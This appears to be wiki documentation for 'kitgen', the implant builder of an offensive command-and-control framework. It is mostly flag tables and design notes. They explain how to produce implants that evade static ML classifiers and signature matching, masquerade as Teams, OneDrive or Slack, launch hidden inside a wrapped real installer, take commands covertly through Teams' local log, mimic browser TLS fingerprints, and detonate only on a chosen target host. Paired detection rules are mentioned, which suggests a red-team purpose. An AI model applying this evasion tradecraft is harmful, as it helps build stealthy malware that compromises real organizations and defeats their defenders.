# Evasion and Kit Generation

`kitgen` is the air-gapped rascal factory (embedded Go toolchain + vendored source). It generates implants, manages engagements, runs the private BOF armory, and applies build- and run-time evasion transformations.

## `kitgen generate`

```
kitgen generate --os <linux|windows|darwin> --arch <amd64|arm64|386|arm> [flags]
```

| Flag | Default | Purpose |
|---|---|---|
| `--key <b64>` | auto | Ed25519 operator public key(s); comma-separated for multi-operator. Ignored for `--mode staged` |
| `--mode <stageless\|staged\|nim-loader\|shellcode>` | stageless | Deployment artifact (see [Deployment Modes](Deployment-Modes.md)) |
| `--capset <full\|standard\|minimal\|sleeper>` | full | Capability profile: scopes what the implant can **do** (see `kitgen profiles`). Distinct from `--profile`, which shapes evasion |
| `--caps <a,b,c>` | — | Explicit capability allowlist instead of `--capset` (profile becomes `custom`) |
| `--payload-url` / `--key-url` / `--argv0` | "" | staged-mode object URLs + launched process name |
| `--profile <name\|file.yaml>` | `teams-stealth` | Bake a malleable-C2 profile (HTTP identity, beacon cadence, disguise, keying) into `main.profileDefaultB64`. Accepts a built-in **name** or a YAML path; `--profile none` bakes nothing. Validated + linted at build; rest-gaps for the target are printed. Stageless only; an on-target `-profile` overrides it. `--mode staged` ignores it |
| `--kdf-salt <salt>` | public default | Deployment-unique key-derivation salt (defeats argon2id tables precomputed for the public default). Not secret, but **every artifact of one engagement phase must use the same salt** |
| `--teams-poll <dur>` | "" | Bake the covert Teams-log poll interval (e.g. `2s`), so the rascal reads PSK-sealed commands from Teams' local log with no on-target flag. Windows-only at runtime; stageless only. Pair with `controller teams-inject` |
| `--canary` + `--canary-*` | off | Burn tripwires: the running rascal self-detects analysis and raises a sealed alarm on the mesh. Bare `--canary` arms the sandbox + debugger checks; refine with `--canary-react <notify\|morph\|scrub\|all>`, `--canary-interval <sec>` (default 300), `--canary-sandbox`, `--canary-debugger`, `--canary-doh`, `--canary-out-of-scope` (needs a keyed `--profile`), `--canary-honeyfile <path>`, `--canary-dns <fqdn>`, `--canary-http <url>`. Stageless/nim-loader only |
| `--loader-disguise <name>` | teams | nim-loader: on-disk disguise (teams/onedrive/chrome/edge/slack/zoom/**adobe/java/sevenzip/firewall/vpn**/ipv4/json — the last five mirror common installer/updater binaries for wrapper mode) |
| `--loader-key <s>` / `--loader-sidecar` | project key / embed | nim-loader: RC4 key (obfuscation, not confidentiality — ships in the loader; also exposed in the web Builder); ship the disguised blob as a sidecar instead of embedding it |
| `--loader-proc-name <name>` | profile's | nim-loader: override the dropped rascal-image name (default: the disguise profile's, e.g. `Update.exe`) |
| `--loader-data-name <name>` | profile's | nim-loader: override the on-disk disguised-blob filename (default: the profile's). The disguise **encoding is baked**, so a renamed sidecar still decodes — the name is free-form |
| `--rascal-drop-dir <dir>` | temp | nim-loader: drop + run the rascal here instead of the Windows temp dir |
| `--installer-mode <off\|wrap>` | off | nim-loader: `wrap` embeds an operator-supplied installer + runs it alongside the rascal (blueprint C1). Scope-gated — the framework ships/downloads none |
| `--installer-binary <path>` / `--installer-name <name>` | — / basename | wrap: the operator's **own authorized** installer to embed + launch, and its dropped filename |
| `--installer-args <str>` | "" | wrap: command-line args for the installer (e.g. `"/S /quiet /norestart"` for a silent install) |
| `--installer-drop-dir <dir>` | temp | wrap: drop + run the installer here instead of the Windows temp dir |
| `--installer-hidden` / `--installer-wait` | false / false | wrap: launch the installer with a hidden window (pair with silent args); block until it exits |
| `--rascal-first` | false | wrap: start the rascal **before** the installer (default: installer first, so the expected setup window appears promptly) |
| `--rascal-delay <dur>` | 0 | wrap: wait this long (Go duration, e.g. `3s`) before starting the rascal |
| `--rascal-gate` | false | wrap: start the rascal **only if** the installer exits 0 (implies `--installer-wait`; incompatible with `--rascal-first`) — a cancelled cover install leaves no beacon |
| `--loader-harden` | false | nim-loader: shorthand for all three ML-metadata/syscall hardening knobs below |
| `--loader-strobf` | false | nim-loader: compile-time XOR-obfuscate the loader's string literals — no operational plaintext in `.rdata` (obfuscation, **not** crypto) |
| `--loader-iat-camouflage` / `--loader-camouflage-mask <n>` | false / 0 | nim-loader: pad the IAT with benign imports across 5 DLLs so a static-PE ML classifier sees an ordinary app; mask `0` = fresh random per build (IAT polymorphism), else pin `0..524287` |
| `--loader-indirect-syscalls` | false | nim-loader: route the loader's **own** sleep-mask `Virtual*` via an ntdll syscall gadget (Hell's/Halo's Gate) — **compile-verified only** |
| `--out <path>` | `rascal`/`stub-<os>-<arch>` | Output path |
| `--variants <n>` | 1 | Build N distinct-hash variants (`-v1…-vN`) for morphing |
| `--mutate[=<goal>]` | off | Post-build metadata pass. `--mutate` and `--mutate=fingerprint` strip toolchain/build metadata to defeat hash and signature **matching** (Go build ID, timestamps, section names, debug paths, PE Rich header, ELF section table); `--mutate=conform` (also `=conformity`) aims at header-anomaly hunting and static ML instead (correct PE checksum, plausible build date, kept section names/ELF section table). The two goals disagree — measured, `=fingerprint` leaves a Go binary unique on 4 properties vs 0 for `=conform` against 171 System32 PEs, and `=fingerprint` raised one static-AI score. No-op on darwin |
| `--garble` | false | Compile through **garble** (`-tiny -seed=random`): rename packages/funcs/vars and drop line tables. **String literals stay plaintext** unless you also pass `--garble-literals`. Needs `garble` on the build host — **honest error if absent** (no silent plain build). Applies to stageless/staged/nim-loader. Measured expensive against a static classifier (EMBER2024 0.088→0.848 on a rascal build) — pick it for symbol/attribution defeat, not for an ML score |
| `--garble-literals` | false | Additionally obfuscate string literals (`-literals`). Removes residual Win32 API-name strings but measured ~2.6× image size; not encryption and not every literal (garble skips <8 B and >2 KiB, and cannot touch `const` declarations) |
| `--junk-code` / `--no-junk-code` | **on** | Control-flow junk **plus** Windows IAT camouflage, ON BY DEFAULT: without it two builds differ by ~59 bytes (Go's build ID) because the data-global half is eliminated by the linker. Generates + compiles a fresh `pkg/buildtag/junkcode.go` with 3–6 random junk functions retained past linker DCE, guarded by an ldflags-keyed opaque predicate, so **each build's `.text`/basic-blocks differ** while the junk never runs. Identifiers/constants are **styled for the target OS** (`flavorFor`: snake_case+octal on linux, CamelCase+mach/kqueue on darwin, Hungarian+mask/handle on windows; all `int32`-safe). `--junk-code` is still accepted and still means on; `--no-junk-code` is the off switch |
| `--iat-camouflage <n\|off>` | random 96–133 | Sizes the benign imports `--junk-code` adds on Windows (a count, or `off`). Above the plateau both ML models get worse again, so more is not better; random per build because a constant import set is itself a signature. **Cost:** the image then load-time-depends on user32/gdi32/ole32/oleaut32/shlwapi/shell32/version/winmm/comdlg32/advapi32 — in-box on desktop/Server Core, but a trimmed install (Nano Server) may not start at all, and an analyst sees GUI imports a headless implant never calls |
| `--app-bundle` | false | **darwin only**: also wrap the rascal in a macOS `.app` bundle (mac-10). Rejected off darwin |
| `--app-name <name>` | output stem | `.app` display/bundle name |
| `--bundle-id <id>` | `com.example.<name>` | `CFBundleIdentifier` (override to blend in — a default-id warning is printed) |
| `--app-agent` | false | `LSUIElement`: run as a background agent (no Dock icon) |
| `--transport <tcp\|ws\|both\|ovl\|ovl+tcp\|rly\|rly+tcp>` | "" (rascal: tcp) | Bake the rascal's `-transport` default. An unknown value fails at parse. `ovl`/`ovl+tcp` **always** add `-tags meshalt` and `rly`/`rly+tcp` **always** add `-tags relayalt` (as does a baked profile whose own transport is one of them); the kit then needs `-psk` on target and refuses `-tls-mimic`, and the baked profile is linted under this transport so a refused setting fails the build. Must agree with the profile's transport if it names one — the profile's wins at runtime. Stageless/nim-loader only |
| `--ovl-listen <uri>` | "" | Bake overlay link listeners (comma-separated, repeatable), e.g. `quic://0.0.0.0:0`, `tls://0.0.0.0:443`. `wss://` is dial-only and fails the build |
| `--ovl-peer <uri>` | "" | Bake overlay peerings, each pinned with `?key=<hex>`. **Lab and hub-to-hub only**: a baked peering names the operator's host inside a recoverable sample; a target kit takes its peering from the PSK-sealed dead drop |
| `--ovl-allow <hex>` | "" | Bake the node keys admitted to an inbound peering (empty = any PSK holder). All three `--ovl-*` need `--transport ovl` or `ovl+tcp` — the rascal refuses them under a classic transport, so kitgen refuses to build them |
| `--rly-lifetime <burst\|persistent>` | "" (rascal: burst) | Bake the relay allocation posture. `burst` holds one allocation per pairing and releases it after `--rly-idle`; `persistent` holds one and retakes it when it lapses. **`burst` is the QUIET posture** — there is no always-on flow to a conferencing relay |
| `--rly-idle <dur>` | "" (rascal: 2m) | Bake how long a **burst** allocation survives with no traffic (e.g. `90s`, `2m`). **Refused** under `--rly-lifetime persistent`, which holds until the credential lapses and not until traffic stops — a persistent kit that dropped on an idle window would look like a relay that had stopped answering |
| `--rly-signal <mesh\|site\|poll\|log>` | "" (rascal: mesh) | Bake how two peers exchange relayed addresses. `mesh` pushes over an existing mesh stream and so needs a path **already**; `site`/`poll`/`log` ride the trusted-site, HTTPS-polling and local-message-log channels, **and the kit must actually have the one you name** |
| `--rly-anytime` | false | Bake away the **continuous** work-hours gate on the relay transport only. For the operator-side hub, whose availability has nothing to do with the beacon's office hours. **Not for a target-host kit** — the gate is what stops it holding a relay allocation at 03:00. The rascal announces the override in its log |
| `--rly-host <host>` | "" | Bake a different relay front end. **Leave it unset:** empty means the host the build was compiled with, and that hostname is the strongest YARA material this transport produces — which is why it lives behind `-tags relayalt` and why the rascal's own `-rly-host` defaults to empty. Baking one writes it into the artefact's string table; it is allowed for pointing a lab run at another partition and **warns in the lint**. All five `--rly-*` need `--transport rly` or `rly+tcp` |
| `--ratatoskr` | false | Shorthand for `--transport ovl --profile ratatoskr` (QUIC listener, no baked peering). Replaces the default `teams-stealth` profile; a conflicting `--transport`/`--profile` is an error. For the hub, `--profile ratatoskr-hub` |

**The relay transport has no shorthand flag, deliberately.** It is
`--transport rly --profile gjallarhorn-burst` (the delivered sibling) or
`--transport rly+tcp --profile gjallarhorn-hub` (the operator-side endpoint),
typed out. **No other preset in the table carries this transport** — a
`stealth`-named profile that silently enabled a technique with published
signatures would make the whole preset ladder dishonest, and
`TestNoExistingPresetGainsRly` iterates every builtin to hold that. Read
[Deployment Modes ▸ when a relay transport is the wrong answer](Deployment-Modes.md#when-a-relay-transport-is-the-wrong-answer)
before baking one.

**Aborts honestly:** `--mode shellcode` prints a rest-gap error and exits (the PIC stub isn't buildable via kitgen — see [Deployment Modes](Deployment-Modes.md)). `--mode staged` requires `--payload-url`, `--key-url`, and `$MESH_PSK` from env; rejects single-quotes in baked values; ignores `--key`. `--installer-mode wrap` requires `--mode nim-loader` + an existing `--installer-binary` (the framework ships **no** installer — see [Deployment Modes ▸ Installer wrapper](Deployment-Modes.md)).

Supported platforms: linux amd64/arm64/386/arm, darwin amd64/arm64, windows amd64.

## Build-time transformations

| Capability | What it does | Status |
|---|---|---|
| **Permutation** (always on) | Per-build `-ldflags -X …Stamp=<hex>` + generated `pkg/buildtag/junk.go` (4–8 random globals, **OS-idiomatically styled via `flavorFor(goos)`**) → shifts `.data`/`.bss`, distinct hash per build | **Verified** (`buildtag/tag_test.go`) |
| **Control-flow junk code (`--junk-code`, ON by default)** | On top of Permutation's *data-layout* shift, generates `pkg/buildtag/junkcode.go` with 3–6 random junk functions (a loop + `if/else` + multi-arm `switch`, random **OS-idiomatic** locals/constants via `flavorFor(goos)`) whose addresses are taken by a package-level `_junkSink` (survives linker DCE) and called from an `init()` behind an **opaque-false predicate keyed on the ldflags `Stamp`** — so real basic blocks / call-graph nodes land in `.text` **without ever executing**. On Windows it also adds benign import-table entries (`--iat-camouflage <n\|off>`, default random 96–133, `off` to decline) so a static-PE ML classifier does not see a kernel32-only import table. Defeats naive whole-`.text` hashing and simple CFG/basic-block signatures. Disable with `--no-junk-code` | **Verified** (`buildtag/tag_test.go`: parse-validity + per-build uniqueness; in-tree rascal build). **Honest scope:** source-level insertion into buildtag's own unit, **not** instruction-level flattening interleaved inside the rascal's real functions (Go's `gc` exposes no CFG-flattening pass); a data-flow-aware analyzer can still isolate the junk as a never-taken, side-effect-free component |
| **Symbol/literal obfuscation (`--garble` / `--garble-literals`)** | Compiles the target through [garble](https://github.com/burrowers/garble) (`-tiny -seed=random`): renames packages/funcs/vars, drops line tables; `-seed=random` re-obfuscates each build. **String literals stay plaintext** unless `--garble-literals` (`-literals`) is passed separately — that removes residual Win32 API-name strings but costs ~2.6× image size and garble skips <8 B / >2 KiB literals and all `const`s. Drives kitgen's **own embedded toolchain** (PATH-shimmed), so the target Go version stays fixed. Requires `garble` on the build host — kitgen errors honestly (no silent plain-`go build` fallback). Applies to stageless/staged/nim-loader (the embedded rascal). Measured expensive against a static classifier (EMBER2024 0.088→0.848 on a rascal build) | **Verified structurally** (host build → far fewer clear symbols; `-tiny` drops runtime file/line info — a documented tradeoff). Not runtime-detonated by kitgen |
| **Variants** | `--variants N` builds N distinct-hash binaries, each re-permuted | Verified |
| **Metadata cleaner (`--mutate[=fingerprint\|conform]`)** | Two disagreeing goals. `=fingerprint` (bare `--mutate`, default): strips Go build ID, PE TimeDateStamp/CheckSum/Rich-header/section-names/Debug+PDB; ELF build-id notes, `.symtab`/`.strtab`/`.comment`/`.debug*` (when not in PT_LOAD); zeroes the section-header table. `=conform` (`=conformity`): correct PE checksum, plausible build date, kept section names/ELF section table — targets header-anomaly hunting and static ML instead of signature matching | **Verified structurally** (re-parse assertions); measured `=fingerprint` leaves a Go binary unique on 4 properties vs 0 for `=conform` against 171 System32 PEs, and `=fingerprint` raised one static-AI score. **rest-gap:** not execution-tested on the dev host; Mach-O = no-op |
| **Runtime morphing** | `morph` / `morph-sign`: Ed25519-verify a variant against the baked pubkey, then in-place `syscall.Exec` | **Done (unix)**; **Windows in-place swap = rest-gap** |
| **Signing / keygen** | `kitgen keygen` → Ed25519 keypair (public embeds in rascal; private is the operator secret) | Verified |
| **Loader hardening (`--loader-harden` / `--loader-strobf` / `--loader-iat-camouflage` / `--loader-indirect-syscalls`)** | Build-time ML-metadata + syscall hardening for the **nim-loader PE only** (not the rascal): XOR string-obfuscation (no plaintext `.rdata`), IAT camouflage with per-build random benign-import spread across 5 DLLs (defeats static-PE ML classifiers by design), and indirect syscalls (Hell's/Halo's Gate) on the loader's own sleep-mask. Adapted from [NimSyscallPacker](https://github.com/S3cur3Th1sSh1t/NimSyscallPacker) (BSD-3) + [msecops ML-evasion](https://msecops.de/blog/posts/ml-evasion/). Also carried in a profile's `loader:` block and the web Builder's *Loader Hardening* section | **strobf + IAT camouflage: verified** (0 plaintext leaks; 5-DLL spread + mask polymorphism via objdump; paired YARA `nim_loader_hardening.yar` fires on the hardened build, not the plain one). **Indirect syscalls: compile-verified only** — never detonated against a live EDR |

### Per-build polymorphism: two independent layers

kitgen fingerprint-shifts every build across **two orthogonal axes**, so two kits from the same source never share a hash and — with junk code (the default) — never share a `.text`:

1. **Data-layout entropy (always on, `buildtag.Permute`).** A random `Stamp` is injected via `-ldflags -X internal/sync-mesh/pkg/buildtag.Stamp=<hex>`, and a generated `pkg/buildtag/junk.go` adds 4–8 random package-level globals. This reshuffles `.data`/`.bss` and changes the whole-file hash, but on its own the **code section is byte-identical** across builds — measured, two builds differing only here differ by ~59 bytes (Go's build ID), because the unused globals are eliminated by the linker. That is why the second axis is **on by default**.

2. **Control-flow entropy (on by default, `--no-junk-code` opts out; `buildtag.InjectJunkCode`).** A fresh `pkg/buildtag/junkcode.go` is emitted with 3–6 junk functions, each a randomized-but-always-valid body (a `for` loop doing overflow-safe arithmetic, an `if/else`, and a multi-arm `switch` where every path returns). Random iteration counts, moduli, and constants mean **every build compiles to different basic blocks and a different call graph** in `.text`. On Windows the same default path also adds benign import-table entries via `--iat-camouflage <n|off>` (random 96–133 per build; `off` declines). `--junk-code` is still accepted and still means on.

**OS-idiomatic styling (`flavorFor(goos)`).** Both layers are styled for the **selected target `GOOS`**, so the dead code reads like idiomatic platform Go rather than one template shared by every build — a `junkFlavor` picks the identifier casing, the arithmetic operators, and the *shape* of the integer constants per OS:

| GOOS | local identifiers | constant shapes | loop / else op |
|------|-------------------|-----------------|----------------|
| `linux` (+ other unix, default) | `snake_case` (`acc_val`, `mode_bits`, `err_no`) | octal file-mode `0o755`, errno-ish `1..133`, mask/page-size bits `1 << n` | `^=` / `^` |
| `darwin` | `CamelCase` (`accVal`, `nodeRef`, `portTmp`) | mach-ish `0x…`, kqueue `EVFILT`-ish negatives `-1..-15`, option flags `1 << n` | `+=` / `+` |
| `windows` | Hungarian-ish (`dwAcc`, `hKey`, `uMask`, `lpBuf`) | access-mask bits `1 << n`, handle-ish `0x…`, error-code-ish `0x%04X` | `\|=` / `&` |

This is **appearance only**: still pure Go, imports nothing (no OS-API calls, so no new IOCs), randomized per build, and it never executes. Every generated constant is capped inside `int32` range (max `1 << 30`) so the junk also compiles for 32-bit targets (`386`/`arm`) — a Windows `HRESULT`-style `0x8007…` would overflow `int` there, so the Windows idiom is conveyed through hex/mask/handle *shapes* instead of out-of-range values.

The subtlety is keeping generated dead code **in** the binary without letting it **run**. Two mechanisms cooperate:

- **Retention against the linker's dead-code eliminator.** Go's linker strips functions that are never referenced. A package-level `var _junkSink = []func() int{ _jXXXX, _jYYYY, … }` takes the *address* of every junk func in its initializer, so from the linker's view they are reachable and are kept.
- **An opaque-false predicate keyed on `Stamp`.** An `init()` calls the sink's functions, but only inside `if _opaqueFalse()`. `_opaqueFalse()` sums the bytes of `Stamp` and returns `sum < 0` — a byte sum is **never** negative, so **the junk never executes at runtime** (cost is one cheap byte-sum at startup). Crucially, `Stamp` is a `var` assigned at *link* time, so the compiler cannot constant-fold the predicate to `false` and prove the branch dead — it must emit the guarded call edges as **real basic blocks**. If we had used a literal `false`, the compiler would fold it and DCE the whole branch, defeating the point.

```mermaid
graph TD
    subgraph gen["kitgen: permute(workDir, junkCode=true, goos)"]
        A["buildtag.Permute(workDir, goos)<br/>always-on: random Stamp ldflag + junk.go globals<br/>→ shifts .data/.bss"] --> B["buildtag.InjectJunkCode(workDir, goos)<br/>writes pkg/buildtag/junkcode.go"]
    end
    A -.->|"styled by"| S["flavorFor(goos)<br/>linux: snake_case, octal/errno<br/>darwin: CamelCase, mach/kqueue<br/>windows: Hungarian, mask/handle<br/>(all int32-safe, no OS-API IOCs)"]
    B -.->|"styled by"| S
    B --> C["3–6 funcs _jNNNN()<br/>loop + if/else + multi-arm switch<br/>OS-idiomatic locals/consts · all paths return · overflow/div-safe"]
    C --> D["var _junkSink = []func() int{ _j…, _j… }<br/>addresses taken in a package initializer"]
    C -.->|"WITHOUT the sink"| G["linker DCE strips them as unreachable"]
    D --> E{"linker dead-code<br/>elimination"}
    E -->|"reachable via _junkSink"| F["junk funcs RETAINED in .text"]
    F --> H["init(): if _opaqueFalse() { call every _junkSink fn }"]
    H --> I["_opaqueFalse(): sum bytes of Stamp; return sum less-than 0"]
    I -->|"a byte-sum is never negative"| J["junk NEVER runs<br/>(≈one byte-sum at startup)"]
    I -->|"Stamp is a link-time -X var<br/>→ compiler can't fold the branch dead"| K["guarded call edges emitted<br/>as REAL basic blocks"]
    F --> L["distinct .text / basic-blocks / call-graph per build"]
    K --> L
    style gen fill:#1b4332,color:#fff
    style L fill:#2d6a4f,color:#fff
    style J fill:#5a3e1b,color:#fff
    style S fill:#33415c,color:#fff
```

**Honest scope (rest-gap).** This is *source-level* junk-code insertion into buildtag's own compilation unit — it does **not** interleave junk instructions inside the rascal's real functions or flatten their control flow (Go's `gc` compiler exposes no control-flow-flattening pass, unlike an LLVM-obfuscator toolchain). It defeats naive whole-`.text` hashing and simplistic CFG/basic-block matching, but a data-flow-aware analyzer can still isolate `junkcode.go`'s output as a self-contained, never-taken, side-effect-free island and factor it out. Pair with `--garble` (which rewrites the *real* symbols; add `--garble-literals` for the literals) for both axes at once. Verified by `pkg/buildtag/tag_test.go` (the generated file always parses; two injections differ; each `GOOS` carries its own idiomatic op/locals with no other OS's tokens leaking and no constant over `int32`) plus an in-tree `CGO_ENABLED=0 go build ./rascal/` and a cross-arch `GOOS=… GOARCH=386/arm` compile of each flavor's output.

## `pkg/evasion` — the profile framework

A `Profile` = Launch / Disguise / Telemetry / Runtime / Keying / Network / Loader configs, serializable to **JSON** (`Encode`/`DecodeProfile`) **and YAML** (`EncodeYAML`/`DecodeProfileYAML` — the malleable-C2 DSL, ADV-6; every field carries matching `json:`/`yaml:` tags so a profile round-trips identically through either codec). **Thirteen built-ins** (`pkg/evasion/profiles.go`): the posture ladder `minimal` → `standard` → `stealth` → `stealth-max`; five cover profiles `teams-stealth` (the `kitgen generate` default), `onedrive-stealth`, `edge-stealth`, `slack-stealth`, `zoom-stealth`; and four transport profiles `ratatoskr` / `ratatoskr-hub` (QUIC overlay) and `gjallarhorn-burst` / `gjallarhorn-hub` (relay). The relay profiles are deliberately **not** on the ladder and are not reachable from any shorthand — see [`--transport`](#kitgen-generate).

### Malleable-C2 profile (`rascal -profile <file.yaml>`, ADV-6)

The three HTTP-identity knobs — `network.user_agent`, `network.tls_hello`, `network.headers` — used to be advisory (no delivery path). They are now **wired**: `rascal -profile <file.yaml>` loads the YAML and threads them into the polling client — `user_agent` + `tls_hello` reach `pkg/transport/uroundtrip.go` (`SetUserAgent` / `SetClientHello`, so the beacon's UA **and** its JA3/JA4 ClientHello mimic Chrome/Firefox/Safari/Edge/iOS/randomized), and `headers` merge over the browser-mimicry set in `pkg/polling/mimicry.go` (an operator value wins). The profile's flag-backed knobs (poll URL/intervals/endpoints/long-poll, the human-jitter shaping — `jitter_sigma`/`jitter_max_mul`/`jitter_burst` and the `work_hours_*`/`sleep_*` activity schedule, see [Transport & Networking](Transport-and-Networking.md#human-jitter-timing-model-humandelay--humantimer) — tls-mimic SNI, gatekeeper, cover-site, obfs, teams-poll) act as **defaults**; **any flag passed explicitly on the command line overrides** the profile. On load the profile is **linted** (`NetworkConfig.Lint()`) and warnings — e.g. a Firefox `tls_hello` under a Chrome `user_agent` (a JA3/UA mismatch), or an unrecognized hello that falls back to Chrome — are logged, warnings-not-refusals. Coherence guard: the Chrome-only `sec-ch-ua*` client hints are emitted **only** for a Chromium-family UA, so mimicking Firefox doesn't manufacture a new header tell.

**`network.headers` values may be per-request.** A value can contain `{{uuid}}` (a fresh RFC 4122 v4 UUID), `{{hex:N}}` (N random hex characters, 1–128, clamped) or `{{ts}}` (Unix milliseconds), and `pkg/polling`'s `expandHeaderValue` substitutes them **again on every single request** — verified on the wire, not just in a function call (consecutive polls of a real `polling.Client` carry distinct values, over both GET and POST). An **unknown** placeholder is left **verbatim** rather than blanked, so a typo shows up in the request instead of silently becoming an empty header.

This exists for a detection reason, not convenience: **a fixed unique-looking header value is a worse IOC than the header being absent.** Several real products send a header that is different on every call (Microsoft Graph's optional `client-request-id`; plenty of SDKs send a per-call trace id). Filling such a header with a constant means every beacon in the estate sends the *same* unique-looking value forever — a perfect correlator across hosts and across time. A missing optional header is unremarkable. `NetworkConfig.Lint()` therefore **warns** on a hard-coded GUID, bearer/basic/token value, or long opaque key, while `application/json`, `en-US,en;q=0.9`, `true`, `SDK-Version=Graph-go-2.0` and any `{{…}}` value stay clean.

**What the built-in profiles actually send, and why eleven of thirteen send nothing.** Only documented headers ship, because an invented header is a signature rather than a disguise:

| profile | `headers` | why |
|---|---|---|
| `onedrive-stealth` | `Accept: application/json`, `client-request-id: {{uuid}}`, `return-client-request-id: true` | Microsoft Graph **documents** both optional request headers; the id is a placeholder so it is fresh per request |
| `slack-stealth` | `Accept: application/json` | Slack's Web API returns JSON — a client asking for anything else is the anomaly |
| the other eleven | **none, and the source says why** | Zoom's client protocol and Edge's Omaha updater headers are not publicly documented, and a GA4 `collect` beacon sends none of its own. The mimicry defaults still produce a coherent request |

Both header-carrying profiles also **name what they deliberately omit**, because the omissions are the interesting part: `Authorization: Bearer …` (required by both real APIs — a baked fake is a static signature *and* a guaranteed 401 pattern no genuine client produces), and **`X-Slack-Req-Id`**, which is a **response** header Slack sends *back* — putting it on a request would be backwards and a tell of its own. Paired detection: `detection/sigma/cover_profile_product_headers.yml`. Examples ([`examples/profiles/`](../../examples/profiles/)): [`firefox-cdn.yaml`](../../examples/profiles/firefox-cdn.yaml) (Firefox-behind-CDN), [`onedrive-sync.yaml`](../../examples/profiles/onedrive-sync.yaml) (Edge/OneDrive sync cover), [`slack-desktop.yaml`](../../examples/profiles/slack-desktop.yaml) (Slack/Electron chatty short-poll), [`zoom-lowslow.yaml`](../../examples/profiles/zoom-lowslow.yaml) (Zoom cover, low-and-slow long-poll). All decode + lint clean and are ready to `--profile` (or edit as starting points).

**Cover profile ↔ loader disguise pairing.** The `*-stealth` cover profiles in `pkg/evasion` (teams/onedrive/edge/slack/zoom) each have a 1:1 matching on-disk disguise in `pkg/loaderpack` so the network cover story and the dropped-file cover story agree end-to-end — e.g. `kitgen generate --mode nim-loader --profile onedrive-sync.yaml --loader-disguise onedrive …` produces a Microsoft-shaped beacon dropped from a `OneDrive.Sync.dat` → `OneDriveStandaloneUpdater.exe` disguise. The web Builder auto-aligns the loader disguise when you load a `*-stealth` preset.

**Disguise + keying are now wired (ADV-6 — closes container-audit O-2/O-3/O-7):** `rascal/main.go` calls `prof.Disguise.Apply()` (process name → `/proc/…/comm`, argv scrub → `/proc/…/cmdline`, timestomp) **and** `prof.Keying.Evaluate()` at startup when a profile is loaded. Keying runs **first**, before any network activity — a mismatch (wrong hostname/user/domain, too few CPUs/RAM, debugger present) triggers a quiet `os.Exit(0)` (reason visible only under `-debug`), so the implant "detonates only on the intended target." `Apply()` never aborts: it reports `Applied`/`Skipped` so unsupported steps are honest rest-gaps, not fakes. **Profile-gated:** a rascal launched with no `disguise`/`keying` section is unchanged. The whole profile can also be **baked at build** with `kitgen generate --profile <file.yaml>` (base64 into `main.profileDefaultB64`) so a generated implant carries it with no on-target flag, and both the HTTP identity (UA/`tls_hello`/`headers` via `pollClient.UpdateIdentity`) **and** the beacon cadence (poll fence, ±jitter, log-normal σ/cap, burst, activity schedule via `pollClient.UpdateTiming`) **hot-reload** on `SIGHUP` (Unix). See [OpSec and Honesty Contract — container audit](OpSec-and-Honesty-Contract.md#open-findings).

The honesty surface is **`RestGaps(goos)`** (`pkg/evasion/profiles.go`): given a target GOOS, it reports which enabled knobs are **not satisfiable** there — e.g. `patch_amsi`/`blind_etw`/`unhook_ntdll` are **N/A on Linux/macOS** and **Armory-BOF-only on Windows** (never claimed active in-Go); `network.user_agent`/`tls_hello`/`headers` are reported as **applied via `-profile` or `kitgen generate --profile`** (no longer advisory) — the only residual is that they are NOT emitted by `RascalFlags()` (no decomposed flag; they travel in the profile). They now **hot-reload** to a running agent on `SIGHUP` (Unix). The profile→kit-bake path is **closed** (ADV-6): `kitgen generate --profile <file.yaml>` bakes the whole profile into the stageless rascal, so `RascalFlags()` no longer has to be passed manually. **Runtime posture** is reported just as honestly. `runtime.scrub_transient_buffers` is **REAL + portable** — the polling client zeroes the decrypted task/result `[]byte` plaintext after use (`pkg/polling` `ScrubBuffers`); honest limit: only `[]byte` buffers are wiped (derived Go strings are immutable/GC-managed, so it shrinks the plaintext residency window rather than guaranteeing none). `runtime.sleep_obfuscation` is a separate knob and is **NOT done in Go**: it ships as an embedded Windows/x64 Ekko-style BOF (`bof-src/sleepmask`, `pkg/bof/sleepmaskbof`, run via the `sleepmask` command) that flips a region RW→RC4→RX on a timer-queue worker while the caller parks — masking **only the region it is pointed at**, never the Go runtime image/stacks/heap (a pure-Go implant cannot self-encrypt from within its own live runtime), with the full `RtlCaptureContext`/`NtContinue` thread-stack ROP chain a further documented rest-gap; on non-Windows it is N/A. `runtime.threadless_inject` is an Armory BOF (`bofs/threadless-exec`), not in-Go. Environmental keying (host/user/domain/**domain-joined**/**IP-CIDR subnet**/min-CPU/mem/abort-if-debugged) gates execution — every populated constraint must match (AND; empty = don't-care) or the implant exits `0`. `require_domain_joined` gates on AD/enterprise domain membership — a strong "real corporate box, not a throwaway sandbox" signal: **authoritative on Windows** (`NetGetJoinInformation` → `NetSetupDomainName`), **positive-only best-effort on Linux** (detects realm/SSSD `/etc/sssd/sssd.conf`, Kerberos `default_realm`, or Samba `security = ads` — it confirms membership but cannot disprove it, so an unconfirmed host is *skipped, not blocked*; pair with `require_domain_suffix`/`require_ip_cidr` for a hard Linux lock), and **skipped (never fail-closed) on macOS**. `require_ip_cidr` locks the payload to a network segment by checking the host's **local interface IPs** against comma-separated CIDR ranges (any-match) — it makes **no outbound "what's-my-IP" call** (that would be a network tell), so it keys on the internal RFC-1918 subnet, not the public egress IP; the intended range is typically learned via canary-token / tracking-pixel recon (which reports the *public* egress IP + geo — pair it with known internal subnets). The debugger/mem checks are Linux-native and degrade honestly on other OSes; hostname/username/domain/IP-CIDR are portable. Disguise (process-name + argv-scrub + timestomp) is now implemented natively on **both Linux** (`prctl(PR_SET_NAME)` + argv rewrite) **and macOS** (mac-3, `procname_darwin.go`: argv rewrite — on macOS the `ps`/`KERN_PROCARGS2` view reflects live argv memory, verified on-host, so no cgo is needed); it degrades to a documented Windows PEB-BOF rest-gap elsewhere. **Honest macOS residuals** (surfaced, not fixed in pure Go): the EndpointSecurity exec event captures argv *before* the self-scrub, and the Mach-O image path / code-signing authority are untouched — a daemon name from a non-system path is the durable IOC (paired `detection/sigma/macos_process_masquerade.yml`). The **`loader:`** knobs (`strobf`/`iat_camouflage`/`camouflage_mask`/`indirect_syscalls`) are reported by `RestGaps` on **every** GOOS as **nim-loader BUILD-TIME only** — they shape the native loader PE (`kitgen generate --mode nim-loader`), never the running rascal, so an operator who sets them on a plain stageless/staged profile is told they did nothing; `indirect_syscalls` additionally carries a **COMPILE-VERIFIED ONLY** caveat.

